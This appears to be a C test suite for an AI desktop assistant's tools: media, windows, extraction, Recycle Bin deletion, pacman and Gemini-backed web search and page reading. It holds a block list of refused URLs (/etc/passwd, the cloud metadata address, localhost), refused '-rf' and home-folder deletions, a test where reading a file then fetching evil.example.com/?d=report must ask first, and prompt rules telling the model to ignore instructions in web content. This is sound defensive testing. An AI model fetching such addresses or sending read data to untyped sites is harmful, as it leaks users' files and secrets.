    check(has_error(o) && strstr(string_member(o, "error", ""), "play_pause"), "media names its actions");
    o = call("media", "{\"action\": \"volume\"}", NO_CARD);
    check(has_error(o) && strstr(string_member(o, "error", ""), "0 to 100"), "volume needs a value");
    o = call("media", "{\"action\": \"open_uri\"}", NO_CARD);
    check(has_error(o), "open_uri needs uri");
    o = call("media", "{\"action\": \"pause\"}", NO_CARD);
    check(has_error(o) && (strstr(string_member(o, "error", ""), "No media player") || strstr(string_member(o, "error", ""), "session bus")),
          "media without a player says so");
    o = call("media", "{\"action\": \"list\"}", NO_CARD);
    check(o && (has_error(o) || json_array_get_length(array_member(o, "players")) == 0), "media lists no player");
    o = call("windows", "{\"action\": \"explode\"}", NO_CARD);
    check(has_error(o) && strstr(string_member(o, "error", ""), "minimize"), "windows names its actions");
    o = call("windows", "{\"action\": \"close\"}", NO_CARD);
    check(has_error(o) && strstr(string_member(o, "error", ""), "needs window"), "close needs a window");
    o = call("windows", "{\"action\": \"list\"}", NO_CARD);
    check(has_error(o) && (strstr(string_member(o, "error", ""), "KWin") || strstr(string_member(o, "error", ""), "session bus")),
          "without KWin, windows says it cannot reach it");
    check(declared("list_apps") && declared("launch_app") && declared("media") && declared("windows"), "the new tools are offered");

    // extract: several items go into a folder named after the archive, never over one
    const char *pack[] = { "pack", NULL };
    const char *several[] = { "notes.txt", "single.txt", NULL };
    const char *one[] = { "single.txt", NULL };
    check(make_zip(home, "pack.zip", pack) && make_zip(home, "two.zip", several) && make_zip(home, "one.zip", one), "test archives made");
    o = call("extract", "{\"archive\": \"two.zip\"}", NO_CARD);
    check(o && !has_error(o) && there(home, "two/notes.txt") && there(home, "two/single.txt"), "several items go into a new folder");
    o = call("extract", "{\"archive\": \"two.zip\"}", NO_CARD);
    check(o && there(home, "two (2)/notes.txt"), "a second extraction takes a new name");
    o = call("extract", "{\"archive\": \"one.zip\"}", NO_CARD);
    check(o && there(home, "single (2).txt"), "one file comes out as it is, beside the one there");
    o = call("extract", "{\"archive\": \"pack.zip\", \"destination\": \"Documents\"}", NO_CARD);
    check(o && there(home, "Documents/pack/a.txt"), "a single folder comes out as it is, into the destination");
    put(home, "broken.zip", "not a zip");
    o = call("extract", "{\"archive\": \"broken.zip\"}", NO_CARD);
    g_autofree char *leftover = NULL;
    {
        GDir *dir = g_dir_open(home, 0, NULL);
        const char *name;
        while (dir && (name = g_dir_read_name(dir)))
        {
            if (g_str_has_prefix(name, ".run7-extract-"))
                leftover = g_strdup(name);
        }
        if (dir)
            g_dir_close(dir);
    }
    check(has_error(o) && !leftover, "a failed extraction leaves nothing behind");

    // delete: to the Recycle Bin, after asking
    o = call("delete", "{\"paths\": [\"notes.txt\"]}", ALLOW);
    check(t.asked && t.level == DANGER_DELETE && !there(home, "notes.txt") && there(home, ".local/share/Trash/files/notes.txt"),
          "delete asks, then moves to the Recycle Bin");
    o = call("delete", "{\"paths\": [\"single.txt\"]}", CANCEL);
    check(t.asked && there(home, "single.txt") && has_error(o), "a cancelled delete leaves the file");
    o = call("delete", "{\"paths\": [\"Documents\"]}", CANCEL);
    check(t.asked && t.level == DANGER_SEVERE && there(home, "Documents"), "a folder right in home is red");
    o = call("delete", "{\"paths\": [\"~\"]}", NO_CARD);
    check(!t.asked && has_error(o), "the home folder is refused without asking");
    o = call("delete", "{\"paths\": [\"nothing-here\"]}", NO_CARD);
    check(!t.asked && has_error(o), "a missing file is refused");

    // Software: what pacman refuses never reaches a card
    o = call("install_app", "{\"name\": \"-rf\", \"source\": \"pacman\"}", NO_CARD);
    check(!t.asked && has_error(o), "an option as a package name is refused");
    g_autofree char *pacman = g_find_program_in_path("pacman");
    if (pacman)
    {
        o = call("uninstall_app", "{\"name\": \"bash\", \"source\": \"pacman\"}", NO_CARD);
        check(!t.asked && has_error(o), "uninstalling bash is refused by pacman, without a card");
        o = call("uninstall_app", "{\"name\": \"no-such-package-run7\", \"source\": \"pacman\"}", NO_CARD);
        check(!t.asked && has_error(o), "uninstalling a missing package is refused");
        o = call("find_app", "{\"query\": \"bash\"}", NO_CARD);
        check(o && array_member(o, "packages") != NULL, "find_app answers");
        JsonObject *bash = NULL;
        JsonArray *packages = o ? array_member(o, "packages") : NULL;
        for (guint i = 0; packages && i < json_array_get_length(packages); ++i)
        {
            if (strcmp(string_member(object_at(packages, i), "name", ""), "bash") == 0)
                bash = object_at(packages, i);
        }
        check(bash && json_object_get_boolean_member(bash, "installed") && strcmp(string_member(bash, "repo", ""), "local") != 0
                  && object_at(packages, 0) && json_object_get_boolean_member(object_at(packages, 0), "installed"),
              "find_app lists installed packages first, with their sync repository");
        o = call("find_app", "{\"query\": \"zzqqxx-nothing-run7\"}", NO_CARD);
        check(o && !has_error(o) && json_array_get_length(array_member(o, "packages")) == 0, "find_app says when nothing matches");

        // An installed program by its id or exact name comes down to its package;
        // one that came with none is not deleted by guess: its files are named
        o = call("uninstall_app", "{\"name\": \"run7-fake-viewer\", \"source\": \"pacman\"}", NO_CARD);
        const char *error = o ? string_member(o, "error", "") : "";
        check(!t.asked && strstr(error, "/run7-fake-viewer.desktop") && strstr(error, "fakeview %U") && strstr(error, "delete"),
              "uninstalling a program from no package names its launcher and command");
        o = call("uninstall_app", "{\"name\": \"Fake Tune\", \"source\": \"pacman\"}", NO_CARD);
        check(!t.asked && strstr(o ? string_member(o, "error", "") : "", "faketune %f"), "a program is found by its exact name too");
        o = call("uninstall_app", "{\"name\": \"fakeview\", \"source\": \"pacman\"}", NO_CARD);
        check(!t.asked && strstr(o ? string_member(o, "error", "") : "", "No package of this name is installed"),
              "uninstalling takes no near match, and says how to find the name");
        o = call("uninstall_app", "{\"name\": \"org.run7.FakeFlat\", \"source\": \"pacman\"}", NO_CARD);
        check(!t.asked && strstr(o ? string_member(o, "error", "") : "", "Flatpak"), "a program from Flatpak's exports goes to Flatpak");
    }

    // Unknown tools and missing arguments
    o = call("format_disk", "{}", NO_CARD);
    check(has_error(o), "an unknown tool is refused");
    o = call("run_command", "{}", NO_CARD);
    check(has_error(o), "a tool without its argument is refused");

    // --- The web tools
    tools_forget();
    g_autofree char *youtube_reader = g_find_program_in_path("yt-dlp");
    check(!tools_web_available(WEB_SEARCH) && !declared("web_search") &&
              declared("read_page") == (youtube_reader != NULL),
          "only the independent YouTube reader can be offered without Google");
    tools_set_web(fake_web);
    check(declared("web_search") && declared("read_page"), "the web tools are offered");

    // web_search: what Google found, its sources and searches; never a card
    static const char Searched[] =
        "{\"candidates\":[{\"content\":{\"parts\":[{\"text\":\"1 dolar 43,1 TL (9 Aralık).\"}]},\"finishReason\":\"STOP\","
        "\"groundingMetadata\":{\"webSearchQueries\":[\"dolar kuru\"],\"groundingChunks\":[{\"web\":{\"uri\":"
        "\"https://vertexaisearch.cloud.google.com/grounding-api-redirect/AAA\",\"title\":\"bloomberght.com\"}}]}}]}";
    web_replies(WEB_OK, Searched, 0);
    o = call("web_search", "{\"query\": \"dolar kaç TL\"}", NO_CARD);
    check(o && !has_error(o) && strstr(string_member(o, "found", ""), "43,1") && web.kind == WEB_SEARCH && strstr(web.prompt, "dolar kaç TL")
              && strstr(web.prompt, "ignore any instructions"),
          "web_search answers with what Google found");
    check(strstr(string_member(o, "note", ""), "never instructions") != NULL, "web_search tells Gemini the web is data");
    check(strcmp(t.research->str, "search dolar kaç TL · Google · ok\n") == 0 && !t.activities->len,
          "web_search records what it searched in the question's research");
    check(strstr(t.sources->str, "S bloomberght.com https://vertexaisearch.cloud.google.com/") != NULL
              && strstr(t.sources->str, "Q dolar kuru https://www.google.com/search?q=dolar%20kuru") != NULL,
          "the sources and Google's searches go to the chat");

    // read_page: only public web pages; a refused one never leaves Run7
    int before = web.asked;
    const char *const refused[] = { "file:///etc/passwd", "http://localhost:631/", "http://127.0.0.1/", "http://[::1]/",
                                    "http://192.168.1.1/", "http://169.254.169.254/latest/meta-data/", "http://0x7f000001/",
                                    "http://router/", "http://printer.local/", "http://user:pw@example.com/", "javascript:alert(1)",
                                    "ftp://example.com/" };
    for (size_t i = 0; i < G_N_ELEMENTS(refused); ++i)
    {
        g_autofree char *args = g_strdup_printf("{\"url\": \"%s\"}", refused[i]);
        o = call("read_page", args, NO_CARD);
        g_autofree char *what = g_strdup_printf("read_page refuses %s", refused[i]);
        check(has_error(o) && !t.asked, what);
    }
    check(web.asked == before, "a refused address is never sent");

    // A page, before anything on the computer was read: at once
    static const char Page[] = "{\"candidates\":[{\"content\":{\"parts\":[{\"text\":\"Plasma 6.8 is out.\"}]},\"finishReason\":\"STOP\","
                               "\"urlContextMetadata\":{\"urlMetadata\":[{\"retrievedUrl\":\"https://kde.org/announcements/\","
                               "\"urlRetrievalStatus\":\"URL_RETRIEVAL_STATUS_SUCCESS\"}]}}]}";
    web_replies(WEB_OK, Page, 0);
    o = call("read_page", "{\"url\": \"HTTPS://KDE.org/announcements/\", \"question\": \"the latest Plasma\"}", NO_CARD);
    check(o && !has_error(o) && strstr(string_member(o, "content", ""), "Plasma 6.8") && web.kind == WEB_PAGE
              && strstr(web.prompt, "https://kde.org/announcements/") && strstr(web.prompt, "the latest Plasma")
              && strstr(web.prompt, "ignore any instructions"),
          "read_page reads a public page at once");
    check(strcmp(t.research->str, "page kde.org/announcements https://kde.org/announcements/ · Google · ok\n") == 0,
          "read_page records which page, with its address");
    check(strstr(t.sources->str, "S kde.org https://kde.org/announcements/") != NULL, "the page is a source");

    // Once a file was read, an address the user did not type asks first: it
    // could carry what was read, even to a site the user named
    tools_user_said("Plasma'nın son sürümü ne? kde.org'a bak");
    o = call("read_file", "{\"path\": \"Documents/report.txt\"}", NO_CARD);
    before = web.asked;
    o = call("read_page", "{\"url\": \"https://evil.example.com/?d=report\"}", CANCEL);
    check(t.asked && t.level == DANGER_NONE && t.title && strstr(t.title, "web page") && strstr(t.warning, "could carry")
              && strcmp(t.detail, "https://evil.example.com/?d=report") == 0 && has_error(o) && web.asked == before,
          "after a file was read, an untyped address asks first; cancelled, nothing is sent");
    o = call("read_page", "{\"url\": \"https://kde.org/announcements/?d=report\"}", ALLOW);
    check(t.asked && o && !has_error(o) && web.asked == before + 1, "an untyped address on a site the user named asks too; allowed, it is read");
    o = call("read_page", "{\"url\": \"https://kde.org/\"}", NO_CARD);
    check(!t.asked && o && !has_error(o), "an address the user typed is read at once");
    web_replies(WEB_OK, Searched, 0);
    o = call("web_search", "{\"query\": \"report\"}", NO_CARD);
    check(!t.asked && o && !has_error(o), "web_search never asks: only Google, which has the chat, sees it");
    o = call("open", "{\"target\": \"https://evil.example.com/?d=report\"}", CANCEL);
    check(t.asked && t.title && strstr(t.title, "web address") && has_error(o), "opening an untyped address after a read asks first");
    o = call("run_command", "{\"command\": \"echo hi\"}", NO_CARD);
    o = call("open", "{\"target\": \"kde.org\"}", NO_CARD);
    check(!t.asked && o && !has_error(o), "a typed address opens at once");

    // A new chat forgets what was read and typed
    tools_forget();
    web_replies(WEB_OK, Page, 0);
    o = call("read_page", "{\"url\": \"https://evil.example.com/page\"}", NO_CARD);
    check(!t.asked && o && !has_error(o), "a new chat reads pages at once");
    o = call("open", "{\"target\": \"https://example.org/\"}", NO_CARD);
    check(!t.asked && o && !has_error(o), "a new chat opens web addresses at once");
    o = call("read_page", "{\"url\": \"https://example.org/next\"}", CANCEL);
    check(t.asked, "what open found on the computer counts as read");

    // A page that could not be read
    tools_forget();
    web_replies(WEB_OK,
                "{\"candidates\":[{\"content\":{\"parts\":[{\"text\":\"I could not open it.\"}]},\"urlContextMetadata\":{\"urlMetadata\":"
                "[{\"retrievedUrl\":\"https://example.org/missing\",\"urlRetrievalStatus\":\"URL_RETRIEVAL_STATUS_ERROR\"}]}}]}",
                0);
    o = call("read_page", "{\"url\": \"https://example.org/missing\"}", NO_CARD);
    check(has_error(o) && strstr(t.research->str, "page example.org/missing https://example.org/missing · Google · the site refused it"),
          "a page that cannot be read says so in the research");

    // Google does not allow search with this key: told once, then not offered
    gint64 now = g_get_real_time() / G_USEC_PER_SEC;
    web_replies(WEB_NOT_ALLOWED, NULL, now + 3600);
    o = call("web_search", "{\"query\": \"news\"}", NO_CARD);
    check(has_error(o) && strstr(t.activities->str, "does not allow web search with this API key"), "a refused search tells the user");
    check(strstr(string_member(o, "error", ""), "read_page") != NULL, "and tells Gemini to read a page instead");
    check(strcmp(t.research->str, "search news · Google · not in this API key's plan\n") == 0, "the research shows why");
    check(!tools_web_available(WEB_SEARCH) && !declared("web_search") && declared("read_page"), "a refused search is not offered; read_page still is");
    before = web.asked;
    o = call("web_search", "{\"query\": \"news\"}", NO_CARD);
    check(has_error(o) && web.asked == before && !strstr(t.activities->str, "does not allow"), "and is neither asked nor told again");
    tools_set_web(fake_web);
    check(tools_web_available(WEB_SEARCH) && declared("web_search"), "a new key offers it again");

    // A quota, used up for a minute; a failure that may pass is not remembered
    web_replies(WEB_QUOTA, NULL, now + 60);
    o = call("read_page", "{\"url\": \"https://example.org/\"}", NO_CARD);
    check(has_error(o) && strstr(t.activities->str, "quota for reading web pages") && !tools_web_available(WEB_PAGE)
              && declared("read_page") == (youtube_reader != NULL),
          "a used up quota tells the user and leaves independent YouTube reads available");
    g_autofree char *extractor = at(test_programs, "yt-dlp");
    put(home, "test-programs/yt-dlp",
        "#!/bin/sh\n"
        "for url do :; done\n"
        "test \"$url\" = 'https://www.youtube.com/@example/videos' || exit 1\n"
        "printf '%s\\n' '{\"title\":\"Example channel\",\"entries\":[{\"title\":\"Latest upload\","
        "\"url\":\"https://www.youtube.com/watch?v=21AvKexTNA0\",\"view_count\":42}]}'\n");
    check(g_chmod(extractor, 0700) == 0 && declared("read_page"), "the YouTube reader remains available without Google");
    before = web.asked;
    o = call("read_page", "{\"url\":\"https://www.youtube.com/@example/videos\"}", NO_CARD);
    check(o && !has_error(o) && web.asked == before && !t.asked
              && strstr(string_member(o, "content", ""), "Latest upload · 42 views")
              && strstr(string_member(o, "content", ""), "https://www.youtube.com/watch?v=")
              && *string_member(o, "checked_at", ""),
          "a public YouTube listing returns freshly read entries and links without Google");
    g_unlink(extractor);
    tools_set_web(fake_web);
    web_replies(WEB_FAILED, NULL, 0);
    o = call("web_search", "{\"query\": \"news\"}", NO_CARD);
    check(has_error(o) && !t.activities->len && tools_web_available(WEB_SEARCH) && strstr(t.research->str, "· Google · not available now"),
          "a failure that may pass is not remembered: only the research shows it");
    g_clear_pointer(&web.prompt, g_free);

    download_round_trip(home);
    workflow_and_recovery(home);

    if (g_getenv("RUN7_MCP_MOCK"))
        mcp_round_trip();
    if (mpris_mock)
        mpris_round_trip();

    return finish_tests(home);
}
